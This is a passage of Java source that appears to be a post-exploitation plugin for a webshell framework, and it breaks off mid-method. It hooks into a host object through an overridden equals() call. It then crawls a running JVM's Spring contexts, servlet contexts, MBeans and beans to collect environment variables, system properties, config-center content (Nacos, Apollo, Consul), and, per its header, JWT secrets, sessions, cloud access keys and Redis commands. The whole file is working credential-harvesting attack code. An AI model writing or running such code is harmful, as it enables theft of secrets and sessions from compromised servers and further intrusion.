import java.io.BufferedInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.lang.reflect.Array;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.security.Key;
import java.security.PrivateKey;
import java.util.ArrayList;
import java.util.Collection;
import java.util.Enumeration;
import java.util.HashSet;
import java.util.IdentityHashMap;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Properties;
import java.util.Set;
import javax.crypto.SecretKey;
import javax.management.MBeanServer;
import javax.management.MBeanServerFactory;
import javax.management.ObjectInstance;
import javax.management.ObjectName;
import javax.net.ssl.SSLSocketFactory;

/**
 * In-memory credential, session, cloud AK/SK, config center, and Redis
 * extraction + command reuse layer (java.code_exec.secrets v1.0.0) for Java 5+.
 *
 * Single top-level class, Java 1.5 compatible (major 49.0), zero inner/anonymous/synthetic classes.
 */
public final class JavaCodeExecSecretsPlugin {

    private static final int DEFAULT_MAX_ITEMS = 500;
    private static final int HARD_MAX_ITEMS = 2000;
    private static final int MAX_STRING_VAL = 16384;
    private static final int MAX_TRAVERSE_OBJECTS = 1200;
    private static final int MAX_TRAVERSE_DEPTH = 4;
    private static final int DEFAULT_REDIS_TIMEOUT_MS = 5000;
    private static final int MAX_REDIS_TIMEOUT_MS = 30000;
    private static final int MAX_RESP_DEPTH = 10;
    private static final int MAX_RESP_ARRAY = 4096;
    private static final int MAX_RESP_BULK = 1024 * 1024;
    private static final char[] B64_CHARS = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/".toCharArray();
    private static final String HEX = "0123456789abcdef";

    private volatile Object hostRef;

    public JavaCodeExecSecretsPlugin() {
    }

    public boolean equals(Object obj) {
        if (obj == this) return true;
        if (!(obj instanceof Object[])) return false;
        Object[] ctx = (Object[]) obj;
        if (ctx.length < 1 || !(ctx[0] instanceof String)) return false;
        String cmd = (String) ctx[0];
        if ("host_bind".equals(cmd)) {
            if (ctx.length >= 2) this.hostRef = ctx[1];
            return true;
        }
        if ("close".equals(cmd)) {
            return true;
        }
        if ("exec".equals(cmd) && ctx.length >= 3 && ctx[1] instanceof Map && ctx[2] instanceof Map) {
            runExec((Map) ctx[1], (Map) ctx[2]);
            return true;
        }
        return false;
    }

    private void runExec(Map args, Map out) {
        long started = System.currentTimeMillis();
        Object host = this.hostRef;
        if (host == null) {
            setErr(out, "host_not_bound", "secrets layer requires java.code_exec.host binding");
            return;
        }
        try {
            String action = argString(args, "action", "scan").trim().toLowerCase(Locale.ENGLISH);
            if ("scan".equals(action)) {
                handleScan(host, args, out);
                return;
            }
            if ("redis_read".equals(action)) {
                handleRedisExec(host, args, out, true);
                return;
            }
            if ("redis_exec".equals(action)) {
                boolean readOnly = "1".equals(argString(args, "read_only", "0"))
                        || "true".equalsIgnoreCase(argString(args, "read_only", "false"));
                handleRedisExec(host, args, out, readOnly);
                return;
            }
            setErr(out, "invalid_action", "unsupported secrets action: " + action);
        } catch (Throwable t) {
            Throwable cause = (t instanceof InvocationTargetException && ((InvocationTargetException) t).getCause() != null)
                    ? ((InvocationTargetException) t).getCause() : t;
            setErr(out, "secrets_error", cause.getClass().getName() + ": " + String.valueOf(cause.getMessage()));
        } finally {
            if (!out.containsKey("duration_ms")) {
                out.put("duration_ms", String.valueOf(System.currentTimeMillis() - started));
            }
        }
    }

    // ==================== Scan Entrypoint ====================

    private void handleScan(Object host, Map args, Map out) {
        Set categories = parseCategories(args.get("categories"));
        int maxItems = parseInt(argString(args, "max_items", String.valueOf(DEFAULT_MAX_ITEMS)), DEFAULT_MAX_ITEMS);
        if (maxItems <= 0) maxItems = DEFAULT_MAX_ITEMS;
        if (maxItems > HARD_MAX_ITEMS) maxItems = HARD_MAX_ITEMS;
        String filter = argString(args, "filter", "").trim().toLowerCase(Locale.ENGLISH);

        List items = new ArrayList();
        List warnings = new ArrayList();
        Set dedupKeys = new HashSet();
        boolean[] truncated = new boolean[]{false};

        IdentityHashMap loaders = new IdentityHashMap();
        IdentityHashMap appContexts = new IdentityHashMap();
        IdentityHashMap servletContexts = new IdentityHashMap();
        List environments = new ArrayList();
        List beans = new ArrayList();
        IdentityHashMap seenObjects = new IdentityHashMap();

        discoverRuntimeGraph(loaders, appContexts, servletContexts, environments, beans, seenObjects, warnings);

        if (categories.contains("env")) {
            scanEnvironment(environments, items, dedupKeys, filter, maxItems, truncated);
        }
        if (categories.contains("config_center") && !truncated[0]) {
            scanConfigCenters(loaders, environments, beans, items, dedupKeys, filter, maxItems, truncated);
        }
        if (categories.contains("jwt") && !truncated[0]) {
            scanJwtAndAuthSecrets(loaders, environments, beans, items, dedupKeys, filter, maxItems, truncated);
        }
        if (categories.contains("session") && !truncated[0]) {
            scanSessions(loaders, appContexts, servletContexts, beans, items, dedupKeys, filter, maxItems, truncated);
        }
        if (categories.contains("cloud_aksk") && !truncated[0]) {
            scanCloudCredentials(loaders, environments, beans, items, dedupKeys, filter, maxItems, truncated);
        }
        List redisHandles = new ArrayList();
        if (categories.contains("redis") && !truncated[0]) {
            scanRedisClientsAndConfig(host, loaders, environments, beans, items, redisHandles, dedupKeys, filter, maxItems, truncated);
        }

        Map counts = new LinkedHashMap();
        counts.put("env", new Integer(0));
        counts.put("config_center", new Integer(0));
        counts.put("jwt", new Integer(0));
        counts.put("session", new Integer(0));
        counts.put("cloud_aksk", new Integer(0));
        counts.put("redis", new Integer(0));
        for (int i = 0; i < items.size(); i++) {
            Map item = (Map) items.get(i);
            String cat = String.valueOf(item.get("category"));
            Object prev = counts.get(cat);
            int cur = prev instanceof Number ? ((Number) prev).intValue() : 0;
            counts.put(cat, new Integer(cur + 1));
        }

        out.put("ok", "1");
        out.put("items", items);
        out.put("total_items", String.valueOf(items.size()));
        out.put("max_items", String.valueOf(maxItems));
        out.put("truncated", truncated[0] ? "1" : "0");
        out.put("counts", counts);
        out.put("redis_handles", redisHandles);
        out.put("warnings", warnings);
        out.put("discovered_contexts", String.valueOf(appContexts.size()));
        out.put("discovered_loaders", String.valueOf(loaders.size()));
        out.put("discovered_beans", String.valueOf(beans.size()));
    }

    private static Set parseCategories(Object raw) {
        Set out = new LinkedHashSet();
        if (raw == null) {
            return defaultCategories();
        }
        List tokens = new ArrayList();
        if (raw instanceof List) {
            List list = (List) raw;
            for (int i = 0; i < list.size(); i++) {
                addSplitTokens(stringVal(list.get(i)), tokens);
            }
        } else if (raw instanceof Object[]) {
            Object[] arr = (Object[]) raw;
            for (int i = 0; i < arr.length; i++) {
                addSplitTokens(stringVal(arr[i]), tokens);
            }
        } else {
            addSplitTokens(stringVal(raw), tokens);
        }
        for (int i = 0; i < tokens.size(); i++) {
            String t = ((String) tokens.get(i)).trim().toLowerCase(Locale.ENGLISH);
            if ("env".equals(t) || "config_center".equals(t) || "jwt".equals(t)
                    || "session".equals(t) || "cloud_aksk".equals(t) || "redis".equals(t)) {
                out.add(t);
            }
        }
        if (out.isEmpty()) {
            return defaultCategories();
        }
        return out;
    }

    private static Set defaultCategories() {
        Set out = new LinkedHashSet();
        out.add("env");
        out.add("config_center");
        out.add("jwt");
        out.add("session");
        out.add("cloud_aksk");
        out.add("redis");
        return out;
    }

    private static void addSplitTokens(String s, List out) {
        if (s == null) return;
        String[] parts = s.split("[,\\r\\n\\s]+");
        for (int i = 0; i < parts.length; i++) {
            String p = parts[i].trim();
            if (p.length() > 0) out.add(p);
        }
    }

    private static void addSecretItem(List items, Set dedupKeys, String filter, int maxItems, boolean[] truncated,
            Map item, String dedupSig) {
        if (filter != null && filter.length() > 0) {
            boolean matched = false;
            for (Iterator it = item.values().iterator(); it.hasNext();) {
                Object v = it.next();
                if (v == null) continue;
                if (String.valueOf(v).toLowerCase(Locale.ENGLISH).indexOf(filter) >= 0) {
                    matched = true;
                    break;
                }
            }
            if (!matched) return;
        }
        if (dedupSig != null && dedupSig.length() > 0 && dedupKeys.contains(dedupSig)) {
            return;
        }
        if (items.size() >= maxItems) {
            truncated[0] = true;
            return;
        }
        if (dedupSig != null && dedupSig.length() > 0) {
            dedupKeys.add(dedupSig);
        }
        items.add(item);
    }

    // ==================== Runtime Discovery (Spring, Servlet, Threads, ShutdownHooks) ====================

    private void discoverRuntimeGraph(IdentityHashMap loaders, IdentityHashMap appContexts,
            IdentityHashMap servletContexts, List environments, List beans, IdentityHashMap seenObjects, List warnings) {
        addLoaderChain(Thread.currentThread().getContextClassLoader(), loaders);
        addLoaderChain(getClass().getClassLoader(), loaders);
        try {
            addLoaderChain(ClassLoader.getSystemClassLoader(), loaders);
        } catch (Throwable ignored) {}

        List threads = collectAllThreads();
        for (int i = 0; i < threads.size(); i++) {
            Thread t = (Thread) threads.get(i);
            try {
                ClassLoader tccl = t.getContextClassLoader();
                if (tccl != null) addLoaderChain(tccl, loaders);
            } catch (Throwable ignored) {}
        }

        // 1. Embedded Spring Boot via ApplicationShutdownHooks
        try {
            Class ash = Class.forName("java.lang.ApplicationShutdownHooks", false, null);
            Object hooksObj = readStaticField(ash, "hooks");
            if (hooksObj instanceof Map) {
                Iterator it = ((Map) hooksObj).keySet().iterator();
                while (it.hasNext()) {
                    Object hook = it.next();
                    if (hook == null) continue;
                    String hName = hook.getClass().getName();
                    if (hName.indexOf("SpringApplicationShutdownHook") >= 0) {
                        collectSpringContextsFromCollection(getFieldVal(hook, "contexts"), "shutdown_hook", appContexts, loaders);
                        collectSpringContextsFromCollection(getFieldVal(hook, "closedContexts"), "shutdown_hook_closed", appContexts, loaders);
                    }
                }
            }
        } catch (Throwable t) {
            warnings.add("shutdown_hook_scan: " + t.getClass().getSimpleName());
        }

        // 2. RequestContextHolder & ContextLoader across discovered loaders
        List loaderSnap = new ArrayList(loaders.keySet());
        for (int i = 0; i < loaderSnap.size(); i++) {
            ClassLoader cl = (ClassLoader) loaderSnap.get(i);
            discoverFromRequestContextHolder(cl, appContexts, servletContexts, loaders);
            discoverFromContextLoader(cl, appContexts, loaders);
            discoverWebServerFromLoader(cl, appContexts, servletContexts, loaders);
        }

        // 3. MBeanServer for SpringApplicationAdmin / Tomcat Contexts
        discoverFromMBeans(appContexts, servletContexts, loaders);

        // Refresh loader list after context discovery
        for (Iterator it = appContexts.keySet().iterator(); it.hasNext();) {
            Object ac = it.next();
            addLoaderChain(ac.getClass().getClassLoader(), loaders);
        }

        // 4. Extract Environments & Singleton Beans from all ApplicationContexts
        IdentityHashMap seenEnvs = new IdentityHashMap();
        for (Iterator it = appContexts.entrySet().iterator(); it.hasNext();) {
            Map.Entry entry = (Map.Entry) it.next();
            Object ac = entry.getKey();
            String ctxLabel = String.valueOf(entry.getValue());
            try {
                Object env = invokeNoArg(ac, "getEnvironment");
                if (env != null && !seenEnvs.containsKey(env)) {
                    seenEnvs.put(env, Boolean.TRUE);
                    environments.add(new Object[]{ctxLabel, env});
                }
            } catch (Throwable ignored) {}
            try {
                Object sc = invokeNoArg(ac, "getServletContext");
                if (sc != null && !servletContexts.containsKey(sc)) {
                    servletContexts.put(sc, ctxLabel);
                }
            } catch (Throwable ignored) {}
            collectBeansFromAppContext(ac, ctxLabel, beans, seenObjects);
        }

        // Also extract ApplicationContexts stored inside ServletContext attributes
        List sctxList = new ArrayList(servletContexts.entrySet());
        for (int i = 0; i < sctxList.size(); i++) {
            Map.Entry e = (Map.Entry) sctxList.get(i);
            Object sc = e.getKey();
            String scLabel = String.valueOf(e.getValue());
            try {
                Object namesObj = invokeNoArg(sc, "getAttributeNames");
                if (namesObj instanceof Enumeration) {
                    Enumeration en = (Enumeration) namesObj;
                    while (en.hasMoreElements()) {
                        String attrName = String.valueOf(en.nextElement());
                        Object val = invokeMethod(sc, "getAttribute", new Class[]{String.class}, new Object[]{attrName});
                        if (val != null && isApplicationContextLike(val) && !appContexts.containsKey(val)) {
                            appContexts.put(val, scLabel + ":" + attrName);
                            Object env = invokeNoArg(val, "getEnvironment");
                            if (env != null && !seenEnvs.containsKey(env)) {
                                seenEnvs.put(env, Boolean.TRUE);
                                environments.add(new Object[]{scLabel, env});
                            }
                            collectBeansFromAppContext(val, scLabel, beans, seenObjects);
                        }
                    }
                }
            } catch (Throwable ignored) {}
        }
    }

    private static void collectSpringContextsFromCollection(Object colObj, String label, IdentityHashMap appContexts, IdentityHashMap loaders) {
        if (colObj instanceof Collection) {
            for (Iterator it = ((Collection) colObj).iterator(); it.hasNext();) {
                Object ac = it.next();
                if (ac == null) continue;
                if (!appContexts.containsKey(ac)) {
                    appContexts.put(ac, label + ":" + describeAppContext(ac));
                }
                addLoaderChain(ac.getClass().getClassLoader(), loaders);
            }
        }
    }

    private static void discoverFromRequestContextHolder(ClassLoader cl, IdentityHashMap appContexts,
            IdentityHashMap servletContexts, IdentityHashMap loaders) {
        try {
            Class holderCls = findLoadedClass(cl, "org.springframework.web.context.request.RequestContextHolder");
            if (holderCls == null) return;
            Object attrs = holderCls.getMethod("getRequestAttributes", new Class[0]).invoke(null, new Object[0]);
            if (attrs == null) return;
            Object req = invokeNoArg(attrs, "getRequest");
            if (req == null) return;
            Object sc = invokeNoArg(req, "getServletContext");
            if (sc != null && !servletContexts.containsKey(sc)) {
                servletContexts.put(sc, "request_context");
            }
            if (sc != null) {
                Class wacUtils = findLoadedClass(cl, "org.springframework.web.context.support.WebApplicationContextUtils");
                if (wacUtils != null) {
                    try {
                        Object root = wacUtils.getMethod("getWebApplicationContext", new Class[]{findInterfaceOrClass(sc, "ServletContext")})
                                .invoke(null, new Object[]{sc});
                        if (root != null && !appContexts.containsKey(root)) {
                            appContexts.put(root, "request_wac:" + describeAppContext(root));
                            addLoaderChain(root.getClass().getClassLoader(), loaders);
                        }
                    } catch (Throwable ignored) {}
                }
            }
        } catch (Throwable ignored) {}
    }

    private static void discoverFromContextLoader(ClassLoader cl, IdentityHashMap appContexts, IdentityHashMap loaders) {
        try {
            Class clCls = findLoadedClass(cl, "org.springframework.web.context.ContextLoader");
            if (clCls == null) return;
            Object current = readStaticField(clCls, "currentContext");
            if (current != null && !appContexts.containsKey(current)) {
                appContexts.put(current, "context_loader:" + describeAppContext(current));
                addLoaderChain(current.getClass().getClassLoader(), loaders);
            }
            Object perThread = readStaticField(clCls, "currentContextPerThread");
            if (perThread instanceof Map) {
                for (Iterator it = ((Map) perThread).values().iterator(); it.hasNext();) {
                    Object ac = it.next();
                    if (ac != null && !appContexts.containsKey(ac)) {
                        appContexts.put(ac, "context_loader_map:" + describeAppContext(ac));
                        addLoaderChain(ac.getClass().getClassLoader(), loaders);
                    }
                }
            }
        } catch (Throwable ignored) {}
    }

    private static void discoverWebServerFromLoader(ClassLoader cl, IdentityHashMap appContexts,
            IdentityHashMap servletContexts, IdentityHashMap loaders) {
        try {
            if (cl.getClass().getName().indexOf("WebappClassLoader") >= 0) {
                Object resources = invokeNoArg(cl, "getResources");
                if (resources != null) {
                    Object ctx = invokeNoArg(resources, "getContext");
                    if (ctx != null) {
                        Object sc = invokeNoArg(ctx, "getServletContext");
                        if (sc != null && !servletContexts.containsKey(sc)) {
                            servletContexts.put(sc, "tomcat_loader");
                        }
                    }
                }
            }
        } catch (Throwable ignored) {}
    }

    private static void discoverFromMBeans(IdentityHashMap appContexts, IdentityHashMap servletContexts, IdentityHashMap loaders) {
        List servers = new ArrayList();
        try {
            ArrayList found = MBeanServerFactory.findMBeanServer(null);
            if (found != null) servers.addAll(found);
        } catch (Throwable ignored) {}
        try {
            MBeanServer plat = java.lang.management.ManagementFactory.getPlatformMBeanServer();
            if (plat != null && !servers.contains(plat)) servers.add(plat);
        } catch (Throwable ignored) {}
        for (int s = 0; s < servers.size(); s++) {
            MBeanServer mbs = (MBeanServer) servers.get(s);
            try {
                Set insts = mbs.queryMBeans(new ObjectName("org.springframework.boot:type=Admin,*"), null);
                for (Iterator it = insts.iterator(); it.hasNext();) {
                    ObjectInstance oi = (ObjectInstance) it.next();
                    Object mbean = unwrapMBeanObject(mbs, oi.getObjectName());
                    if (mbean != null) {
                        Object ac = getFieldVal(mbean, "context");
                        if (ac != null && isApplicationContextLike(ac) && !appContexts.containsKey(ac)) {
                            appContexts.put(ac, "spring_admin_mbean:" + describeAppContext(ac));
                            addLoaderChain(ac.getClass().getClassLoader(), loaders);
                        }
                    }
                }
            } catch (Throwable ignored) {}
            try {
                Set insts = mbs.queryMBeans(new ObjectName("*:type=Context,*"), null);
                for (Iterator it = insts.iterator(); it.hasNext();) {
                    ObjectInstance oi = (ObjectInstance) it.next();
                    Object mbean = unwrapMBeanObject(mbs, oi.getObjectName());
                    if (mbean != null) {
                        Object sc = invokeNoArg(mbean, "getServletContext");
                        if (sc != null && !servletContexts.containsKey(sc)) {
                            servletContexts.put(sc, "mbean_context:" + oi.getObjectName().getCanonicalName());
                        }
                    }
                }
            } catch (Throwable ignored) {}
        }
    }

    private static Object unwrapMBeanObject(MBeanServer mbs, ObjectName name) {
        try {
            Object raw = mbs.getAttribute(name, "managedResource");
            if (raw != null) return raw;
        } catch (Throwable ignored) {}
        try {
            Object repo = getFieldVal(mbs, "mbsInterceptor");
            if (repo == null) repo = getFieldVal(mbs, "repository");
            Object obj = repo != null ? invokeMethod(repo, "retrieve", new Class[]{ObjectName.class}, new Object[]{name}) : null;
            if (obj != null) {
                Object res = getFieldVal(obj, "resource");
                return res != null ? res : obj;
            }
        } catch (Throwable ignored) {}
        return null;
    }

    private static void collectBeansFromAppContext(Object ac, String ctxLabel, List beans, IdentityHashMap seenObjects) {
        Object bf = null;
        try {
            bf = invokeNoArg(ac, "getBeanFactory");
        } catch (Throwable ignored) {}
        if (bf == null) {
            bf = getFieldVal(ac, "beanFactory");
        }
        if (bf != null) {
            Object singletons = getFieldVal(bf, "singletonObjects");
            if (singletons instanceof Map) {
                for (Iterator it = ((Map) singletons).entrySet().iterator(); it.hasNext();) {
                    Map.Entry e = (Map.Entry) it.next();
                    Object bean = e.getValue();
                    if (bean != null && !seenObjects.containsKey(bean)) {
                        seenObjects.put(bean, Boolean.TRUE);
                        beans.add(new Object[]{ctxLabel, String.valueOf(e.getKey()), bean});
                    }
                }
                return;
            }
        }
        try {
            Object namesObj = invokeNoArg(ac, "getBeanDefinitionNames");
            if (namesObj instanceof String[]) {
                String[] names = (String[]) namesObj;
                for (int i = 0; i < names.length; i++) {
                    try {
                        if (bf != null) {
                            Object has = invokeMethod(bf, "containsSingleton", new Class[]{String.class}, new Object[]{names[i]});
                            if (!Boolean.TRUE.equals(has)) continue;
                        }
                        Object bean = invokeMethod(ac, "getBean", new Class[]{String.class}, new Object[]{names[i]});
                        if (bean != null && !seenObjects.containsKey(bean)) {
                            seenObjects.put(bean, Boolean.TRUE);
                            beans.add(new Object[]{ctxLabel, names[i], bean});
                        }
                    } catch (Throwable ignored) {}
                }
            }
        } catch (Throwable ignored) {}
    }

    // ==================== Category 1: env ====================

    private static void scanEnvironment(List environments, List items, Set dedupKeys, String filter, int maxItems, boolean[] truncated) {
        for (int i = 0; i < environments.size() && !truncated[0]; i++) {
            Object[] entry = (Object[]) environments.get(i);
            String ctxLabel = (String) entry[0];
            Object env = entry[1];
            try {
                Object sourcesObj = invokeNoArg(env, "getPropertySources");
                if (!(sourcesObj instanceof Iterable)) continue;
                for (Iterator it = ((Iterable) sourcesObj).iterator(); it.hasNext() && !truncated[0];) {
                    Object ps = it.next();
                    extractPropertySourceItems(ps, ctxLabel, env, items, dedupKeys, filter, maxItems, truncated, 0);
                }
            } catch (Throwable ignored) {}
        }

        // System properties
        Properties props = System.getProperties();
        for (Iterator it = props.entrySet().iterator(); it.hasNext() && !truncated[0];) {
            Map.Entry e = (Map.Entry) it.next();
            String k = String.valueOf(e.getKey());
            String v = safePlaintext(e.getValue());
            Map item = new LinkedHashMap();
            item.put("category", "env");
            item.put("source", "system_property");
            item.put("property_source", "systemProperties");
            item.put("key", k);
            item.put("value", v);
            addSecretItem(items, dedupKeys, filter, maxItems, truncated, item, "env:sys:" + k);
        }

        // Process environment variables
        Map sysEnv = System.getenv();
        for (Iterator it = sysEnv.entrySet().iterator(); it.hasNext() && !truncated[0];) {
            Map.Entry e = (Map.Entry) it.next();
            String k = String.valueOf(e.getKey());
            String v = safePlaintext(e.getValue());
            Map item = new LinkedHashMap();
            item.put("category", "env");
            item.put("source", "process_env");
            item.put("property_source", "systemEnvironment");
            item.put("key", k);
            item.put("value", v);
            addSecretItem(items, dedupKeys, filter, maxItems, truncated, item, "env:proc:" + k);
        }
    }

    private static void extractPropertySourceItems(Object ps, String ctxLabel, Object env, List items, Set dedupKeys,
            String filter, int maxItems, boolean[] truncated, int depth) {
        if (ps == null || depth > 4 || items.size() >= maxItems) return;
        String psName = "";
        try { psName = String.valueOf(invokeNoArg(ps, "getName")); } catch (Throwable ignored) {}
        String psClass = ps.getClass().getName();

        // CompositePropertySource recursion
        try {
            Object nested = invokeNoArg(ps, "getPropertySources");
            if (nested instanceof Collection) {
                for (Iterator it = ((Collection) nested).iterator(); it.hasNext() && !truncated[0];) {
                    extractPropertySourceItems(it.next(), ctxLabel, env, items, dedupKeys, filter, maxItems, truncated, depth + 1);
                }
            }
        } catch (Throwable ignored) {}

        boolean enumerated = false;
        try {
            Object namesObj = invokeNoArg(ps, "getPropertyNames");
            if (namesObj instanceof String[]) {
                enumerated = true;
                String[] names = (String[]) namesObj;
                for (int i = 0; i < names.length && !truncated[0]; i++) {
                    String k = names[i];
                    Object rawVal = null;
                    try { rawVal = invokeMethod(ps, "getProperty", new Class[]{String.class}, new Object[]{k}); } catch (Throwable ignored) {}
                    String v = unwrapOriginTracked(rawVal);
                    Map item = new LinkedHashMap();
                    item.put("category", "env");
                    item.put("source", "spring_env");
                    item.put("context", ctxLabel);
                    item.put("property_source", psName);
                    item.put("property_source_class", psClass);
                    item.put("key", k);
                    item.put("value", v);
                    addSecretItem(items, dedupKeys, filter, maxItems, truncated, item, "env:spring:" + ctxLabel + ":" + psName + ":" + k);
                }
            }
        } catch (Throwable ignored) {}

        if (!enumerated) {
            try {
                Object src = invokeNoArg(ps, "getSource");
                if (src instanceof Map) {
                    for (Iterator it = ((Map) src).entrySet().iterator(); it.hasNext() && !truncated[0];) {
                        Map.Entry e = (Map.Entry) it.next();
                        String k = String.valueOf(e.getKey());
                        String v = unwrapOriginTracked(e.getValue());
                        Map item = new LinkedHashMap();
                        item.put("category", "env");
                        item.put("source", "spring_env");
                        item.put("context", ctxLabel);
                        item.put("property_source", psName);
                        item.put("property_source_class", psClass);
                        item.put("key", k);
                        item.put("value", v);
                        addSecretItem(items, dedupKeys, filter, maxItems, truncated, item, "env:spring:" + ctxLabel + ":" + psName + ":" + k);
                    }
                }
            } catch (Throwable ignored) {}
        }
    }

    // ==================== Category 2: config_center (Nacos / Apollo / Spring Cloud Config / Consul) ====================

    private static void scanConfigCenters(IdentityHashMap loaders, List environments, List beans, List items,
            Set dedupKeys, String filter, int maxItems, boolean[] truncated) {
        // 2a. Inspect PropertySources matching config centers
        for (int i = 0; i < environments.size() && !truncated[0]; i++) {
            Object[] entry = (Object[]) environments.get(i);
            String ctxLabel = (String) entry[0];
            Object env = entry[1];
            try {
                Object sourcesObj = invokeNoArg(env, "getPropertySources");
                if (!(sourcesObj instanceof Iterable)) continue;
                for (Iterator it = ((Iterable) sourcesObj).iterator(); it.hasNext() && !truncated[0];) {
                    Object ps = it.next();
                    if (ps == null) continue;
                    String psName = String.valueOf(invokeNoArg(ps, "getName"));
                    String psClass = ps.getClass().getName();
                    String lower = (psName + " " + psClass).toLowerCase(Locale.ENGLISH);
                    String provider = detectConfigCenterProvider(lower);
                    if (provider.length() > 0) {
                        extractConfigCenterPropertySource(ps, provider, ctxLabel, psName, items, dedupKeys, filter, maxItems, truncated);
                    }
                }
            } catch (Throwable ignored) {}
        }

        // 2b. Deep scan beans & static registries for Nacos / Apollo / Spring Cloud Config / Consul
        IdentityHashMap visited = new IdentityHashMap();
        List queue = new ArrayList();
        for (int i = 0; i < beans.size(); i++) {
            Object[] b = (Object[]) beans.get(i);
            queue.add(new Object[]{b[0] + ":" + b[1], b[2], new Integer(0)});
        }

        // Also seed from Nacos ConfigFactory / Apollo ConfigService static registries
        seedConfigCenterStatics(loaders, queue);

        int inspected = 0;
        while (!queue.isEmpty() && inspected < MAX_TRAVERSE_OBJECTS && !truncated[0]) {
            Object[] node = (Object[]) queue.remove(0);
            String pathLabel = (String) node[0];
            Object obj = node[1];
            int depth = ((Integer) node[2]).intValue();
            if (obj == null || visited.containsKey(obj)) continue;
            visited.put(obj, Boolean.TRUE);
            inspected++;

            String clsName = obj.getClass().getName();
            String lower = clsName.toLowerCase(Locale.ENGLISH);

            if (lower.indexOf("nacos") >= 0) {
                extractNacosObject(obj, pathLabel, items, dedupKeys, filter, maxItems, truncated);
            }
            if (lower.indexOf("apollo") >= 0) {
                extractApolloObject(obj, pathLabel, items, dedupKeys, filter, maxItems, truncated);
            }
            if (lower.indexOf("configclientproperties") >= 0 || lower.indexOf("configserver") >= 0) {
                extractSpringCloudConfigObject(obj, pathLabel, items, dedupKeys, filter, maxItems, truncated);
            }
            if (lower.indexOf("consul") >= 0) {
                extractConsulObject(obj, pathLabel, items, dedupKeys, filter, maxItems, truncated);
            }

            if (depth < MAX_TRAVERSE_DEPTH && shouldTraverseConfigObject(lower)) {
                enqueueChildFields(obj, pathLabel, depth + 1, queue);
            }
        }
    }

    private static String detectConfigCenterProvider(String lower) {
        if (lower.indexOf("nacos") >= 0) return "nacos";
        if (lower.indexOf("apollo") >= 0) return "apollo";
        if (lower.indexOf("consul") >= 0) return "consul";
        if (lower.indexOf("configserver") >= 0 || lower.indexOf("configclient") >= 0
                || lower.indexOf("bootstrapproperties") >= 0) return "spring_cloud_config";
        return "";
    }

    private static void extractConfigCenterPropertySource(Object ps, String provider, String ctxLabel, String psName,
            List items, Set dedupKeys, String filter, int maxItems, boolean[] truncated) {
        Map entries = readPropertySourceMap(ps);
        if (entries.isEmpty()) return;
        Map item = new LinkedHashMap();
        item.put("category", "config_center");
        item.put("provider", provider);
        item.put("source", "property_source");
        item.put("context", ctxLabel);
        item.put("property_source", psName);
        String group = stringVal(getFieldVal(ps, "group"));
        String dataId = stringVal(getFieldVal(ps, "dataId"));
        String ns = stringVal(getFieldVal(ps, "namespace"));
        if (group.length() > 0) item.put("group", group);
        if (dataId.length() > 0) item.put("data_id", dataId);
        if (ns.length() > 0) item.put("namespace", ns);
        item.put("entries", entries);
        item.put("entry_count", String.valueOf(entries.size()));
        addSecretItem(items, dedupKeys, filter, maxItems, truncated, item,
                "cc:ps:" + provider + ":" + psName + ":" + entries.size());
    }

    private static void seedConfigCenterStatics(IdentityHashMap loaders, List queue) {
        for (Iterator it = loaders.keySet().iterator(); it.hasNext();) {
            ClassLoader cl = (ClassLoader) it.next();
            Class cmCls = findLoadedClass(cl, "com.ctrip.framework.apollo.internals.DefaultConfigManager");
            if (cmCls == null) cmCls = findLoadedClass(cl, "com.ctrip.framework.apollo.ConfigService");
            if (cmCls != null) {
                Object mgr = readStaticField(cmCls, "s_configManager");
                if (mgr != null) queue.add(new Object[]{"apollo_static", mgr, new Integer(0)});
            }
            Class nacosFactory = findLoadedClass(cl, "com.alibaba.nacos.api.config.ConfigFactory");
            if (nacosFactory == null) nacosFactory = findLoadedClass(cl, "com.alibaba.nacos.client.config.NacosConfigService");
            if (nacosFactory != null) {
                Object inst = readStaticField(nacosFactory, "INSTANCE");
                if (inst != null) queue.add(new Object[]{"nacos_static", inst, new Integer(0)});
            }
        }
    }

    private static void extractNacosObject(Object obj, String pathLabel, List items, Set dedupKeys,
            String filter, int maxItems, boolean[] truncated) {
        String clsName = obj.getClass().getName();
        if (clsName.indexOf("CacheData") >= 0) {
            String dataId = firstString(getFieldVal(obj, "dataId"), invokeNoArgSafe(obj, "getDataId"));
            String group = firstString(getFieldVal(obj, "group"), invokeNoArgSafe(obj, "getGroup"));
            String tenant = firstString(getFieldVal(obj, "tenant"), invokeNoArgSafe(obj, "getTenant"));
            String content = firstString(getFieldVal(obj, "content"), invokeNoArgSafe(obj, "getContent"));
            String md5 = firstString(getFieldVal(obj, "md5"), invokeNoArgSafe(obj, "getMd5"));
            Map item = new LinkedHashMap();
            item.put("category", "config_center");
            item.put("provider", "nacos");
            item.put("source", "nacos_cache_data");
            item.put("object_path", pathLabel);
            item.put("data_id", dataId);
            item.put("group", group);
            item.put("namespace", tenant);
            item.put("md5", md5);
            item.put("content", safePlaintext(content));
            addSecretItem(items, dedupKeys, filter, maxItems, truncated, item,
                    "cc:nacos:cache:" + tenant + ":" + group + ":" + dataId);
            return;
        }
        if (clsName.indexOf("ClientWorker") >= 0) {
            Object cacheMap = getFieldVal(obj, "cacheMap");
            if (cacheMap != null && cacheMap.getClass().getName().indexOf("AtomicReference") >= 0) {
                cacheMap = invokeNoArgSafe(cacheMap, "get");
            }
            if (cacheMap instanceof Map) {
                for (Iterator it = ((Map) cacheMap).values().iterator(); it.hasNext() && !truncated[0];) {
                    Object cd = it.next();
                    if (cd != null) extractNacosObject(cd, pathLabel + ".cacheMap", items, dedupKeys, filter, maxItems, truncated);
                }
            }
        }
        if (clsName.indexOf("NacosConfigService") >= 0 || clsName.indexOf("NacosConfigProperties") >= 0
                || clsName.indexOf("ServerListManager") >= 0 || clsName.indexOf("HttpAgent") >= 0) {
            Map meta = new LinkedHashMap();
            putIfNonEmpty(meta, "server_addr", firstString(getFieldVal(obj, "serverAddr"), getFieldVal(obj, "serverUrls"), invokeNoArgSafe(obj, "getServerUrls")));
